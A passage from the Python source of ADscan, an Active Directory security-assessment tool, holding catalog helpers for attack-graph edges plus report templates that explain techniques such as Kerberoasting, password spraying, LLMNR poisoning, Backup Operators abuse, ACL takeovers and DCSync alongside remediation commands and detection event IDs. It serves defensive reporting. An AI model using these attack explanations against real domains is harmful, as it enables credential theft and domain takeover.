    finding is never silently suppressed by a gate it should not have reached.
    The per-entry :attr:`AttackStepCatalogEntry.source_tier_gated` flag is the
    SSOT; a ``vuln_key``-bearing entry that leaves it ``None`` fails CI
    (``tests/unit/test_catalog_source_tier_gated_total.py``).

    Args:
        relation: A graph edge's ``relation`` token, in any casing.

    Returns:
        ``True`` for a tier-gated finding, ``False`` for a CONDITION finding or
        an unknown relation.
    """
    entry = get_attack_step_entry(normalize_execution_relation(relation))
    if entry is None:
        return False
    return bool(entry.source_tier_gated)


def get_exploitation_relation_vuln_keys() -> dict[str, str]:
    """Return relation->vuln_key mappings for exploitation-style classification."""
    return {
        relation: str(entry.vuln_key)
        for relation, entry in ATTACK_STEP_CATALOG.items()
        if isinstance(entry.vuln_key, str) and entry.vuln_key.strip()
    }


#: Built once at import — :func:`classify_edge_relation` runs per edge on every
#: graph save, so it must not rebuild the mapping on each call.
_EXPLOITATION_RELATION_VULN_KEYS: dict[str, str] = get_exploitation_relation_vuln_keys()


def classify_edge_relation(relation: str) -> tuple[str, str | None]:
    """Return the ``(category, vuln_key)`` an attack-graph edge carries.

    The single definition of what makes a graph edge *reportable*: an edge whose
    relation names a catalog technique is ``("exploitation", <vuln_key>)`` and is
    what :func:`~adscan_internal.services.attack_graph_findings.sync_attack_graph_findings`
    turns into a client finding; everything else is ``("relationship", None)``
    and only shapes attack paths.

    It lives here, on the catalog that already owns ``vuln_key``, so the two
    consumers that must never disagree can share it: the persistence seam that
    stamps the pair onto every edge before it reaches ``attack_graph.json``, and
    the derivation that reads the pair back off an edge written by an older
    build. Two graph writers once persisted edges without it, and noPac,
    PrintNightmare and the whole NTLMv1 family were invisible to the report of
    any scan whose workspace was never reopened.

    Args:
        relation: A graph edge's ``relation`` token, in any casing or punctuation.

    Returns:
        ``("exploitation", vuln_key)`` for a catalog technique that owns a
        ``vuln_key``, else ``("relationship", None)``.
    """
    vuln_key = _EXPLOITATION_RELATION_VULN_KEYS.get(_relation_lookup_key(relation))
    if vuln_key:
        return "exploitation", vuln_key
    return "relationship", None


def ntlmv1_crack_support_for(account_type: str) -> str:
    """Return the ``CrackNTLMv1`` support classification for a captured account.

    A user account has a human-chosen password, so a captured NetNTLMv1
    challenge/response for that user is wordlist-crackable ("supported"). A
    machine account has a random DC-generated password, so only DES rainbow
    tables recover it ("unsupported" until an on-prem/VPS rainbow backend
    lands — see BACKLOG "NTLMv1 offline-crack capability"). The catalog's
    ``CrackNTLMv1`` entry keeps its static ``unsupported`` default (the
    coercion-relay, machine-targeted avenue); this helper is consulted at the
    crack-success materialization site to decide whether a SPECIFIC cracked
    principal should be recorded as an exploited (supported) edge instead.
    """
    return "supported" if account_type == "user" else "unsupported"


# ── BloodHound CE edge helpers ─────────────────────────────────────────────────


def get_bh_native_relations() -> frozenset[str]:
    """Return the set of catalog relation keys that exist natively in BH CE's graph.

    ADscan-custom relations (LocalAdminPassReuse, Timeroasting, DumpLSA, etc.)
    are excluded because they are not stored as edges in BloodHound.
    """
    return frozenset(
        rel for rel, entry in ATTACK_STEP_CATALOG.items() if entry.bh_native
    )


def get_bh_native_acl_cypher_names() -> frozenset[str]:
    """Return BH-native Cypher type names for ACL/ACE-derived edges.

    The catalog marks ACL semantics explicitly via ``is_acl_edge`` so Phase 2
    BloodHound queries and similar collection logic stay synchronized when new
    ACL-backed attack steps are added.
    """
    result: set[str] = set()
    for entry in ATTACK_STEP_CATALOG.values():
        if not entry.bh_native or not entry.is_acl_edge:
            continue
        result.update(entry.bh_cypher_names)
    return frozenset(result)


def get_bh_cypher_relation_types() -> tuple[str, ...]:
    """Return BH CE Cypher relationship type names for all catalog entries that have them.

    Includes both BH-native edge names and ADscan's own relation names (e.g.
    Kerberoasting, ASREPRoasting, PasswordSpray, UserAsPass, BlankPassword,
    ComputerPre2k). ADscan no longer writes to BloodHound CE: these names are
    kept as the shared relation vocabulary of the native attack graph.

    Returns a sorted, deduplicated tuple of PascalCase type strings.
    """
    result: list[str] = []
    for entry in ATTACK_STEP_CATALOG.values():
        if entry.bh_cypher_names:
            result.extend(entry.bh_cypher_names)
    return tuple(sorted(set(result)))


def get_bh_canonical_cypher_name(relation: str) -> str:
    """Return the canonical BH CE Cypher type name for a relation string.

    Handles variants like ``ADCSESC9`` → ``ADCSESC9a`` where BH CE splits a
    single ESC into multiple sub-types (a/b).  The first ``bh_cypher_name`` in
    the catalog entry is used as the canonical form.  If the relation is unknown
    or already canonical, the input is returned unchanged.

    Args:
        relation: Raw relation string (e.g. ``"ADCSESC9"``, ``"adcsesc9"``).

    Returns:
        Canonical BH CE Cypher type string (e.g. ``"ADCSESC9a"``).
    """
    key = str(relation or "").strip().lower().replace("-", "")
    # Direct catalog key match (e.g. "adcsesc9" → entry with bh_cypher_names=("ADCSESC9a","ADCSESC9b"))
    entry = ATTACK_STEP_CATALOG.get(key)
    if entry and entry.bh_cypher_names:
        return entry.bh_cypher_names[0]
    # Try matching against existing bh_cypher_names (e.g. "adcsesc9a" already canonical)
    for catalog_entry in ATTACK_STEP_CATALOG.values():
        if key in {n.lower() for n in catalog_entry.bh_cypher_names}:
            return catalog_entry.bh_cypher_names[0]
    # Unknown — return as-is (uppercase for Cypher conventions)
    return str(relation or "").strip()


def get_bh_native_adcs_cypher_names() -> frozenset[str]:
    """Return Cypher type names for ADCS escalation edges that BH CE creates natively.

    These are the ESC techniques that BloodHound CE's own ingestor adds to the
    graph.  Non-native ADCS variants (ESC2, ESC5, ESC7, ESC8, ESC11, ESC15) are
    excluded because BH CE does not create those edges natively.
    """
    _adcs_prefixes = ("ADCS",)
    _adcs_exact = {"CoerceAndRelayNTLMToADCS"}
    result: set[str] = set()
    for entry in ATTACK_STEP_CATALOG.values():
        if not entry.bh_native:
            continue
        for name in entry.bh_cypher_names:
            if any(name.startswith(p) for p in _adcs_prefixes) or name in _adcs_exact:
                result.add(name)
    return frozenset(result)


# ── Remediation metadata helpers ──────────────────────────────────────────────


def get_step_metadata(relation: str) -> dict[str, Any]:
    """Return remediation + MITRE metadata for a relation as a plain dict."""
    entry = get_attack_step_entry(relation)
    if entry is None:
        return {}
    return {
        "remediation_complexity": entry.remediation_complexity,
        "remediation_effort": entry.remediation_effort,
        "can_fully_mitigate": entry.can_fully_mitigate,
        "mitre_technique_id": entry.mitre_technique_id,
        "mitre_technique_name": entry.mitre_technique_name,
        "detection_event_ids": entry.detection_event_ids,
    }


def get_step_remediation_complexity(relation: str) -> str:
    """Return remediation complexity for a relation. Defaults to 'medium'."""
    entry = get_attack_step_entry(relation)
    return entry.remediation_complexity if entry else "medium"


def get_step_complexity_rank(relation: str) -> int:
    """Return numeric rank for sorting by remediation complexity (higher = harder)."""
    return _COMPLEXITY_ORDER.get(get_step_remediation_complexity(relation), 1)


def can_fully_mitigate_step(relation: str) -> bool:
    """Return True if the step can be fully eliminated from attack paths."""
    entry = get_attack_step_entry(relation)
    return entry.can_fully_mitigate if entry else True


def get_step_mitre(relation: str) -> tuple[str | None, str | None]:
    """Return (mitre_technique_id, mitre_technique_name) for a relation."""
    entry = get_attack_step_entry(relation)
    if entry is None:
        return None, None
    return entry.mitre_technique_id, entry.mitre_technique_name


def get_step_detection_event_ids(relation: str) -> tuple[str, ...]:
    """Return Windows Event IDs relevant for detecting this step."""
    entry = get_attack_step_entry(relation)
    return entry.detection_event_ids if entry else ()


# ── Narrative rendering (BloodHound-style, reusable from web + reports) ───────

# Narrative templates for the most common relations. These are kept here (and
# not in the report template) so the CLI, PDF report, DOCX report, and web
# service can all share one source of truth. Placeholder syntax:
#   {source} / {target}           — display names
#   {source_type} / {target_type} — "user" | "computer" | "group" | ...
#   {template}                    — ADCS template name (when applicable)
#   {relation}                    — human-formatted relation label
#
# The templates are registered after the main _CATALOG_ENTRIES tuple so we
# don't have to retype the existing 99 entries; a separate overlay dict keeps
# this manageable and easy to extend incrementally.

_NARRATIVE_OVERLAYS: dict[str, dict[str, Any]] = {
    "kerberoasting": {
        "short": "{source} can request service tickets for {target} and crack the TGS-REP offline to recover the service account password.",
        "long": (
            "Kerberoasting allows {source_type} {source} to request a Kerberos service "
            "ticket (TGS-REP) for the service account {target}. Because the ticket is "
            "encrypted with the target account's NTLM hash, an attacker can extract it "
            "and mount an offline brute-force attack against weak passwords. "
            "Once cracked, the attacker fully impersonates {target}."
        ),
        "remediation": (
            "Enforce strong, random passwords (25+ chars) or migrate the account to a Group Managed Service Account (gMSA).",
            "Enable AES-only encryption on the service account (msDS-SupportedEncryptionTypes) and disable RC4 where possible.",
            "Monitor Windows Event ID 4769 with ticket_encryption_type=0x17 (RC4) to detect roasting attempts.",
        ),
    },
    "gpppassword": {
        "short": (
            "{source} can read a Group Policy Preferences XML in SYSVOL whose "
            "cpassword field is encrypted with a key Microsoft published, so the "
            "stored credential for {target} decrypts offline."
        ),
        "long": (
            "Group Policy Preferences let administrators push local account "
            "passwords to domain machines through XML files (Groups.xml, "
            "Services.xml, ScheduledTasks.xml, DataSources.xml, Printers.xml, "
            "Drives.xml) stored in SYSVOL. The password is placed in a "
            "cpassword field and encrypted with AES-256, but Microsoft "
            "published the static encryption key in its documentation, so the "
            "value decrypts with no brute-forcing required. {gpp_access_clause} "
            "Microsoft's MS14-025 "
            "update (2014) stopped GPP from being used to set NEW passwords, "
            "but it did not remove or invalidate files created before the "
            "patch, so an old Groups.xml left in SYSVOL stays exploitable "
            "indefinitely."
        ),
        "remediation": (
            "Find and remove every GPP XML file in SYSVOL that carries a cpassword field (Groups.xml, Services.xml, ScheduledTasks.xml, DataSources.xml, Printers.xml, Drives.xml).",
            "Confirm MS14-025 (KB2962486) is installed on all domain controllers so Group Policy Preferences can no longer be used to set a new password.",
            "Rotate every account whose password was ever stored in a GPP file: the exposed value must be treated as permanently compromised, not just removed from SYSVOL.",
            "Audit Group Policy Objects for any remaining GPP-based credential deployment (scheduled tasks, mapped drives, data sources) and migrate those to Group Managed Service Accounts or LAPS-managed local passwords.",
        ),
    },
    "passwordinshare": {
        "short": (
            "{actor} recovered a stored credential from a file on an SMB "
            "share. {share_secret_access_clause}"
        ),
        "long": (
            "Files placed on network shares, such as configuration exports, "
            "deployment scripts, backup copies, and old documentation, "
            "commonly carry plaintext credentials, API keys, or connection "
            "strings left behind during provisioning or troubleshooting. "
            "Unlike a managed secrets store, a share is rarely audited for "
            "what it accumulates over time, so a credential dropped there "
            "years ago can still be live and usable today. "
            "{share_secret_access_clause}"
        ),
        "remediation": (
            "{share_secret_access_removal}",
            "{share_secret_account_hardening}",
            "{share_secret_file_removal}",
            "{share_secret_rotation}",
        ),
    },
    "backupoperatorescalation": {
        "short": (
            "Backup Operators membership grants {actor} SeBackupPrivilege, which "
            "lets that account read the domain controller's registry hives (SAM, SECURITY, "
            "SYSTEM) and the NTDS database, recovering credential material up to "
            "the DC machine account and domain secrets."
        ),
        "long": (
            "The Backup Operators group is granted SeBackupPrivilege so its members "
            "can back up any file regardless of its ACL, which by design includes "
            "the registry hives and the ntds.dit database on a domain controller. "
            "In this path the privilege belongs to {actor}, and that account can "
            "turn it into credential theft in two ways. "
            "It can read the SECURITY, SYSTEM, and SAM hives remotely and recover "
            "the local SAM accounts and LSA secrets, including the domain "
            "controller's own machine-account key. It can also take a shadow copy "
            "of the system volume, read ntds.dit out of that copy together with the "
            "SYSTEM hive, and extract every domain credential hash offline. The "
            "privilege bypasses the file ACL on purpose, so no further "
            "misconfiguration is needed beyond the group membership itself. That is "
            "why Backup Operators is treated as a Tier-0 escalation-capable group: "
            "holding it is one well-known step away from owning the domain."
        ),
        "remediation": (
            "Audit Backup Operators membership with Get-ADGroupMember -Identity 'Backup Operators' -Recursive, then remove every account that is not a dedicated, monitored backup service identity: interactive admins and user accounts do not belong in this group.",
            "If backup software genuinely needs SeBackupPrivilege, scope it to a single dedicated service account running only on the backup host, never to a shared or interactive administrator, and document that account as Tier-0-equivalent.",
            "Constrain the 'Back up files and directories' user right through Group Policy (Computer Configuration > Policies > Windows Settings > Security Settings > Local Policies > User Rights Assignment) so only the intended service principal is granted SeBackupPrivilege on domain controllers.",
            "Alert on privileged-use of this right: monitor Event ID 4672 (special privileges assigned at logon) for the Backup Operators identity and Event ID 4663 for access to the NTDS directory and the SAM/SECURITY/SYSTEM hives, so any hive or ntds.dit read outside the scheduled backup window is investigated.",
        ),
    },
    "passwordspray": {
        "short": (
            "Password spraying tries ONE common password across MANY accounts, "
            "staying under the lockout threshold, so a single weak or default "
            "password anywhere in the domain yields a foothold without locking "
            "anyone out."
        ),
        "long": (
            "Brute-forcing one account trips account lockout within a few "
            "attempts. Password spraying inverts that: one candidate password "
            "(a season and year such as Summer2024!, a value like Welcome1, the "
            "company name, or an empty or default password) is tested against "
            "the whole user list, with each account tried only once per round. "
            "Because the rounds are spaced to respect the domain's "
            "lockoutThreshold and observation window, badPwdCount never climbs "
            "high enough to lock any single account, so the attack stays quiet "
            "from the point of view of any one user. Large directories almost "
            "always contain at least one account whose owner chose a weak or "
            "never-changed default password, which makes spraying a dependable "
            "entry vector for an unauthenticated or low-privileged attacker. The "
            "only prerequisite is a valid list of usernames, and that list is "
            "cheap to obtain: anonymous or authenticated LDAP enumeration of the "
            "directory returns every sAMAccountName. In this path {actor} uses "
            "that foothold against {target}."
        ),
        "remediation": (
            "Enforce a strong password policy and ban common and seasonal passwords: where Azure AD Password Protection (or an on-prem banned-password list) is available, deploy it to reject values like Welcome1 and Summer2024!, and audit the current baseline with Get-ADDefaultDomainPasswordPolicy.",
            "Set a sane Account Lockout Policy via GPO (Computer Configuration > Policies > Windows Settings > Security Settings > Account Policies > Account Lockout Policy): a lockout threshold with an observation window long enough to blunt spraying, tuned against lockout-denial-of-service so a spray cannot trivially lock the whole directory.",
            "Require multi-factor authentication on every externally reachable service (VPN, webmail, remote access, federation endpoints), so a guessed password alone does not grant access.",
            "Monitor Security event 4625 (failed logon) and 4771 (Kerberos pre-authentication failure) for the spray signature (many distinct target accounts, a single source, one password, all inside one observation window), and alert on that pattern rather than on per-account failure counts.",
        ),
    },
    "useraspass": {
        "short": (
            "The account {target} uses its own username as its password, so a "
            "single guess (the sAMAccountName itself) authenticates as the "
            "account."
        ),
        "long": (
            "A common weak-credential class is an account whose password equals "
            "its username, or a close variant of it. The username is public: "
            "anonymous or authenticated LDAP enumeration of the directory returns "
            "every sAMAccountName, so the password is effectively already known "
            "and no cracking is involved. Testing each account's name as its own "
            "password across the domain's account list yields a foothold; when "
            "the attempts are spaced under the lockout observation window, not a "
            "single account is locked out. This pattern tends to survive on "
            "service, test, and default accounts that were created quickly and "
            "never revisited, which is why it stays a dependable entry vector on "
            "large or loosely maintained directories. In this path {actor} uses "
            "that foothold against {target}."
        ),
        "remediation": (
            "Enforce a password policy that rejects the username or account name as a password: where Azure AD Password Protection (or an on-prem banned-password list) is available, add the account-name and its common variants to the banned list, and audit the current baseline with Get-ADDefaultDomainPasswordPolicy.",
            "Run a credential audit to find accounts whose password equals their username and force a reset with Set-ADAccountPassword followed by Set-ADUser -ChangePasswordAtLogon $true, prioritizing service, test, and default accounts, which carry this pattern most often.",
            "Set an Account Lockout Policy via GPO (Computer Configuration > Policies > Windows Settings > Security Settings > Account Policies > Account Lockout Policy): a lockout threshold with an observation window long enough to blunt a spaced spray, tuned so a spray cannot trivially lock the whole directory.",
            "Require multi-factor authentication on every externally reachable service (VPN, webmail, remote access, federation endpoints) so a guessed name-as-password does not by itself grant access.",
            "Monitor Security event 4625 (failed logon) and 4771 (Kerberos pre-authentication failure) for the spray signature (many distinct target accounts from a single source inside one observation window), and alert on that pattern rather than on per-account failure counts.",
        ),
    },
    "userdescription": {
        "short": (
            "A plaintext credential is stored in {target}'s LDAP description or "
            "info attribute, which any authenticated (and often any anonymous) "
            "directory read returns, so the password is disclosed directly with "
            "no cracking needed."
        ),
        "long": (
            "Administrators sometimes record a password, a temporary password, or "
            "a service credential in an account's description or info attribute "
            "for convenience. Those attributes are readable by every "
            "authenticated domain user by default, and on some domains by "
            "anonymous binds as well, so the secret is disclosed in cleartext to "
            "anyone who enumerates the directory. ADscan reads these attributes "
            "over LDAP and verifies any recovered value against the domain to "
            "confirm a working login. No privilege escalation or cracking is "
            "required: the credential is simply sitting in a world-readable "
            "field. It stays a low-effort entry vector on domains with loose "
            "hygiene, and in this path {actor} uses a value recovered this way "
            "against {target}."
        ),
        "remediation": (
            'Audit every account\'s description and info attribute for stored secrets with Get-ADUser -Filter {Description -like "*"} -Properties Description, info | Select-Object SamAccountName, Description, info, and review each result by hand for anything password-shaped.',
            "For every credential found, clear the attribute (Set-ADUser -Identity <account> -Clear Description, info) and rotate the exposed password immediately with Set-ADAccountPassword: the value must be treated as compromised, not merely hidden.",
            "Train administrators never to store passwords in directory attributes, and document an approved secrets store (a privileged-access or secrets-management system) as the only place service credentials belong.",
            "Where feasible, tighten read access on sensitive attributes: remove anonymous LDAP read (dsHeuristics), and review the default authenticated-users read ACL on accounts that carry sensitive descriptive data.",
            "Schedule the description/info audit to run on a recurring basis so a newly added secret is caught quickly, and alert on directory reads of these attributes via Event ID 4662 where object auditing is enabled.",
        ),
    },
    "poisoncapturentlmv2crack": {
        "short": (
            "{target}'s authentication was captured by answering a name lookup broadcast "
            "on the network segment, with no account."
        ),
        "long": (
            "A host on the network segment asked the local network to resolve a name "
            "through LLMNR, NBT-NS or mDNS, which accept an answer from any device. "
            "Answering from the same segment made the host authenticate as {target}, and "
            "the captured NetNTLMv2 response can be cracked offline into {target}'s "
            "password. No account and no permission are needed, only a position on the "
            "segment where the request was broadcast."
        ),
        "remediation": (
            "Turn off LLMNR (Group Policy: Turn off multicast name resolution = Enabled) and "
            "disable NetBIOS over TCP/IP and mDNS on every computer.",
            "Rotate {target}'s password and give it a long passphrase that resists offline "
            "cracking.",
            "Requiring SMB signing stops a captured authentication from being relayed, but "
            "not the capture or the offline cracking.",
        ),
    },
    "asreproasting": {
        "short": "{target} has pre-authentication disabled, so {source} can request an AS-REP and crack it offline.",
        "long": (
            "ASREPRoasting targets accounts, in this path {target}, that have "
            "Kerberos pre-authentication disabled (DONT_REQ_PREAUTH flag). Any "
            "unauthenticated attacker (including {source}) can request an AS-REP "
            "message encrypted with the account's password-derived key and crack "
            "it offline. Successful cracking yields full credentials for {target}."
        ),
        "remediation": (
            "Enable Kerberos pre-authentication for {target} (clear DONT_REQ_PREAUTH in userAccountControl).",
            "Enforce strong passwords on accounts that must keep pre-auth disabled.",
            "Monitor Event ID 4768 with pre-authentication type 0 for anomalous requests.",
        ),
    },
    "genericall": {
        "short": "{source_type} {source} has full control over {target_type} {target}.",
        "long": (
            "GenericAll grants {source_type} {source} full read and write control "
            "over {target_type} {target}. {acl_abuse_clause}"
        ),
        "remediation": (
            "Remove the GenericAll ACE that {source} holds over {target} (distinguished name "
            "`{target_dn}`). List "
            'what {source} currently holds on it with `(Get-Acl "AD:\\{target_dn}").Access | '
            "Where-Object IdentityReference -like '*{source_identity}*'`, then delete those entries "
            'with `dsacls "{target_dn}" /R "{netbios_domain}\\{source_identity}"`. Before: the entry reads '
            "ActiveDirectoryRights=GenericAll, AccessControlType=Allow. After: the same query "
            "returns nothing for that principal.",
            "Grant back only the rights the delegation actually needs, never full control. "
            "{acl_full_control_rationale} {acl_scoped_grant_example}",
            "Confirm no other principal holds equivalent control over the same object: "
            '`(Get-Acl "AD:\\{target_dn}").Access | Where-Object { $_.ActiveDirectoryRights '
            "-match 'GenericAll|WriteDacl|WriteOwner' -and $_.AccessControlType -eq 'Allow' }`. "
            "Anything returned other than Domain Admins, Enterprise Admins or SYSTEM is the same "
            "finding under a different principal.",
            "{acl_inheritance_hardening}",
            "Audit the change: Event ID 5136 records the modified access control list on the "
            "object, and Event ID 4662 records the object access itself. Both require DS Access "
            "auditing to be enabled on the container.",
        ),
    },
    "genericwrite": {
        "short": "{source} can modify {target_type} {target}'s attributes, {acl_abuse_short}.",
        "long": (
            "GenericWrite gives {source_type} {source} the ability to modify most "
            "attributes of {target_type} {target}. {acl_abuse_clause}"
        ),
        "remediation": (
            "Remove the GenericWrite ACE that {source} holds on {target} (distinguished name "
            "`{target_dn}`). List "
            'what {source} currently holds on it with `(Get-Acl "AD:\\{target_dn}").Access | '
            "Where-Object IdentityReference -like '*{source_identity}*'`, then delete those entries "
            'with `dsacls "{target_dn}" /R "{netbios_domain}\\{source_identity}"`. Before: the entry reads '
            "ActiveDirectoryRights=GenericWrite (or WriteProperty covering every attribute). "
            "After: the same query returns nothing for that principal.",
            "Grant back only the specific attributes the delegation needs, rather than write "
            "access to the object. {genericwrite_attr_rationale}",
            "{genericwrite_written_check}",
            "{genericwrite_residue_sweep}",
            "{genericwrite_audit}",
        ),
    },
    "writedacl": {
        "short": "{source} can rewrite the ACL of {target_type} {target} and grant itself full control.",
        "long": (
            "WriteDACL lets {source} modify the discretionary access control list "
            "(DACL) of {target_type} {target}. An attacker adds an ACE granting "
            "themselves full control, then escalates as if they owned the object "
            "directly. {acl_abuse_clause}"
        ),
        "remediation": (
            "Remove the WriteDACL ACE that {source} holds on {target} (distinguished name "
            "`{target_dn}`). List what {source} currently holds on it with `(Get-Acl "
            "\"AD:\\{target_dn}\").Access | Where-Object IdentityReference -like '*{source_identity}*'`, "
            'then delete those entries with `dsacls "{target_dn}" /R "{netbios_domain}\\{source_identity}"`. '
            "Before: the entry reads ActiveDirectoryRights=WriteDacl, AccessControlType=Allow. After: "
            "the same query returns nothing for that principal.",
            "Grant back only the delegation the principal genuinely needs, never write access to the "
            "object's security descriptor. WriteDACL is a takeover because the holder can rewrite the "
            "DACL to add any right it wants: a GenericAll ACE granting itself full control, or, when "
            "{target} is the domain (or a domain controller) object, the two replication rights "
            "(DS-Replication-Get-Changes and DS-Replication-Get-Changes-All) that authorise a DCSync of "
            "every secret in the directory, krbtgt included. Use the Delegation of Control wizard for a "
            "scoped grant instead of a broad WriteDacl.",
            "Clear anything the principal already wrote through the ACE before removing it, or the "
            "takeover survives the fix. Read the object's ACL and look for ACEs the principal added: "
            '`(Get-Acl "AD:\\{target_dn}").Access | Where-Object { $_.ActiveDirectoryRights -match '
            "'GenericAll|WriteDacl|WriteOwner' -or $_.ObjectType -in "
            "'1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' }`. The two "
            "GUIDs are the Get-Changes and Get-Changes-All replication rights; anything returned for a "
            "principal other than Domain Admins, Enterprise Admins, Domain Controllers or SYSTEM should "
            'be removed with `dsacls "{target_dn}" /R "{netbios_domain}\\<principal>"`.',
            "Confirm no other principal holds equivalent control over the same object: "
            '`(Get-Acl "AD:\\{target_dn}").Access | Where-Object { $_.ActiveDirectoryRights -match '
            "'GenericAll|WriteDacl|WriteOwner' -and $_.AccessControlType -eq 'Allow' }`. Anything "
            "returned other than Domain Admins, Enterprise Admins or SYSTEM is the same finding under a "
            "different principal.",
            "Audit the change: Event ID 5136 records the modified access control list on the object, and "
            "Event ID 4662 records the directory-replication access itself. Both require DS Access "
            "auditing to be enabled on the container.",
        ),
    },
    "writeowner": {
        "short": "{source} can take ownership of {target_type} {target} and grant itself full control.",
        "long": (
            "WriteOwner allows {source} to take ownership of {target_type} {target}. "
            "Once ownership is seized, the attacker rewrites the DACL at will to grant "
            "full control over the object. {acl_abuse_clause}"
        ),
        "remediation": (
            "Reset the owner of {target} to an administrative group, then remove the WriteOwner ACE "
            "that {source} holds. Ownership is the abuse: the owner can rewrite the DACL at will, so "
            "re-owning comes first: "
            '`$acl = Get-Acl "AD:\\{target_dn}"; '
            "$acl.SetOwner([System.Security.Principal.NTAccount]'{netbios_domain}\\Domain Admins'); "
            'Set-Acl "AD:\\{target_dn}" $acl`. Then delete the principal\'s ACE with '
            '`dsacls "{target_dn}" /R "{netbios_domain}\\{source_identity}"`. Before: '
            '`(Get-Acl "AD:\\{target_dn}").Owner` returns {source} (or a group it controls) and its ACE '
            "reads ActiveDirectoryRights=WriteOwner. After: the owner is Domain Admins and the query "
            "returns nothing for that principal.",
            "Clear anything the principal already did through ownership before removing the right, or the "
            "takeover survives the fix. Once it owned {target} it could have rewritten the DACL, so read "
            'the ACL and remove any ACE it added: `(Get-Acl "AD:\\{target_dn}").Access | Where-Object { '
            "$_.ActiveDirectoryRights -match 'GenericAll|WriteDacl|WriteOwner' -and $_.AccessControlType "
            "-eq 'Allow' }`. Anything returned for a principal other than Domain Admins, Enterprise "
            'Admins, Domain Controllers or SYSTEM should be removed with `dsacls "{target_dn}" /R '
            '"{netbios_domain}\\<principal>"`.',
            "Grant back only the delegation the principal genuinely needs, never WriteOwner (or full "
            "control). Use the Delegation of Control wizard, or a scoped attribute-level ACE such as "
            '`dsacls "{target_dn}" /G "{netbios_domain}\\<group>:WP;description"`, so the delegation cannot reach '
            "the object's ownership or its whole DACL.",
            "Add {target} to Protected Users where it is an account, and keep Tier 0 objects out of the "
            "organisational units ordinary delegation applies to, so a future broad grant cannot reach "
            "them by inheritance.",
            "Audit the change: Event ID 5136 records the modified access control list and the owner "
            "change on the object. It requires DS Access auditing to be enabled on the container.",
        ),
    },
    "forcechangepassword": {
        "short": "{source} can reset the password of {target} without knowing the old one.",
        "long": (
            "The User-Force-Change-Password extended right lets {source} set a new "
            "password on {target} without knowing the current password. The "
            "attacker resets the password and authenticates as {target} directly, "
            "completely taking over the account."
        ),
        "remediation": (
            "Remove the User-Force-Change-Password extended right from {source} on {target}.",
            "Review delegated password-reset rights. They should be granted only to helpdesk / tier-appropriate personnel.",
        ),
    },
    "addmember": {
        "short": "{source} can add itself to {target}, inheriting all of the group's privileges.",
        "long": (
            "AddMember on the {target} group lets {source} add arbitrary principals "
            "(including itself) as members. Any privilege granted to {target}, "
            "often through nested group chains, is inherited immediately by the "
            "attacker."
        ),
        "remediation": (
            "Remove the AddMember extended right from {source} on {target}.",
            "Audit recent group membership changes via Event ID 4728/4732/4756.",
        ),
    },
    "addself": {
        "short": "{source} can join the {target} group directly.",
        "long": (
            "AddSelf lets {source} add itself (but not others) to the {target} "
            "group. After self-insertion, {source} inherits every privilege held "
            "by {target}, often a fast path to tier-0 via nested group chains."
        ),
        "remediation": (
            "Remove the AddSelf extended right from {source} on {target}.",
        ),
    },
    "readlapspassword": {
        "short": "{source} can read the local administrator password of {target} from AD.",
        "long": (
            "The ReadLAPSPassword edge means {source} has the Control Access right "
            "on the ms-Mcs-AdmPwd (or ms-LAPS-Password) attribute of {target}. "
            "{source} simply queries the attribute via LDAP to retrieve the local "
            "Administrator password in cleartext and pivots to {target}."
        ),
        "remediation": (
            "Remove the Control Access ACE on ms-Mcs-AdmPwd / ms-LAPS-Password from {source} on {target}.",
            "Audit LDAP reads of ms-LAPS-Password via Event ID 4662 with the LAPS GUID.",
        ),
    },
    "readgmsapassword": {
        "short": "{source} can retrieve the managed password of gMSA {target}.",
        "long": (
            "ReadGMSAPassword lets {source} read the msDS-ManagedPassword attribute "
            "of the group-Managed Service Account {target}, yielding the current "
            "password blob. {source} then derives the NT hash and impersonates "
            "{target} directly."
        ),
        "remediation": (
            "Remove {source} from the msDS-GroupMSAMembership of {target}.",
            "Minimize the gMSA password-retrieval principals to the service hosts that actually need them.",
        ),
    },
    "allowedtodelegate": {
        "short": "{source} can impersonate any user (including Domain Admins) to {target}.",
        "long": (
            "{source} is configured for Kerberos constrained delegation to "
            "services on {target} (msDS-AllowedToDelegateTo). An attacker who "
            "controls {source} can request tickets as any user in the domain "
            "(including tier-0 admins) to services on {target}, fully compromising "
            "it."
        ),
        "remediation": (
            "Remove services from msDS-AllowedToDelegateTo on {source}, or replace with Resource-Based Constrained Delegation.",
            "Add sensitive accounts to the Protected Users group or flag them as 'Account is sensitive and cannot be delegated'.",
        ),
    },
    "allowedtoact": {
        "short": "{source} can impersonate any user to {target}.",
        "long": (
            "Resource-Based Constrained Delegation (RBCD) on {target} lists "
            "{source} in msDS-AllowedToActOnBehalfOfOtherIdentity. An attacker "
            "with control of {source} can request S4U2Self + S4U2Proxy tickets "
            "to impersonate any user (including Domain Admins) to {target}, "
            "fully compromising the host."
        ),
        "remediation": (
            "Clear msDS-AllowedToActOnBehalfOfOtherIdentity on {target} (or prune the offending entry).",
            "Audit writes to msDS-AllowedToActOnBehalfOfOtherIdentity (Event 5136) as high-severity.",
        ),
    },
    "addkeycredentiallink": {
        "short": "{source} can attach a certificate-backed key to {target} and authenticate as it via PKINIT.",
        "long": (
            "AddKeyCredentialLink lets {source} write a new "
            "msDS-KeyCredentialLink entry on {target}. {source} then authenticates "
            "as {target} via PKINIT using the attacker-controlled certificate, "
            "obtaining a TGT and the NT hash of {target} without touching the "
            "password."
        ),
        "remediation": (
            "Remove the Write rights on msDS-KeyCredentialLink from {source} on {target}.",
            "Deploy the KeyCredentialLink auditing rule and alert on Event ID 5136 with attribute msDS-KeyCredentialLink.",
        ),
    },
    "dcsync": {
        "short": "{source} can replicate secrets from the domain and extract the krbtgt hash.",
        "long": (
            "{source} holds the Replicating Directory Changes and Replicating "
            "Directory Changes All extended rights on the domain, meaning it can "
            "pull password hashes for any account via the DRSUAPI protocol "
            "(DCSync). Extracting the krbtgt hash yields persistent golden-ticket "
            "capability and full domain compromise."
        ),
        "remediation": (
            "Remove DS-Replication-Get-Changes and DS-Replication-Get-Changes-All extended rights from {source} on the domain.",
            "Limit these rights to DCs and approved replication service accounts only.",
            "Alert on DCSync via Event ID 4662 with the replication GUIDs from non-DC sources.",
        ),
    },
    "memberof": {
        "short": "{source} is a member of {target} and inherits its privileges.",
        "long": (
            "{source} is a direct or nested member of {target}. All privileges "
            "held by {target}, including any onward attack-path edges, are "
            "inherited by {source}."
        ),
        "remediation": (
            "Remove {source} from {target} if the membership is not strictly "
            "required: Remove-ADGroupMember -Identity '{target_identity}' -Members "
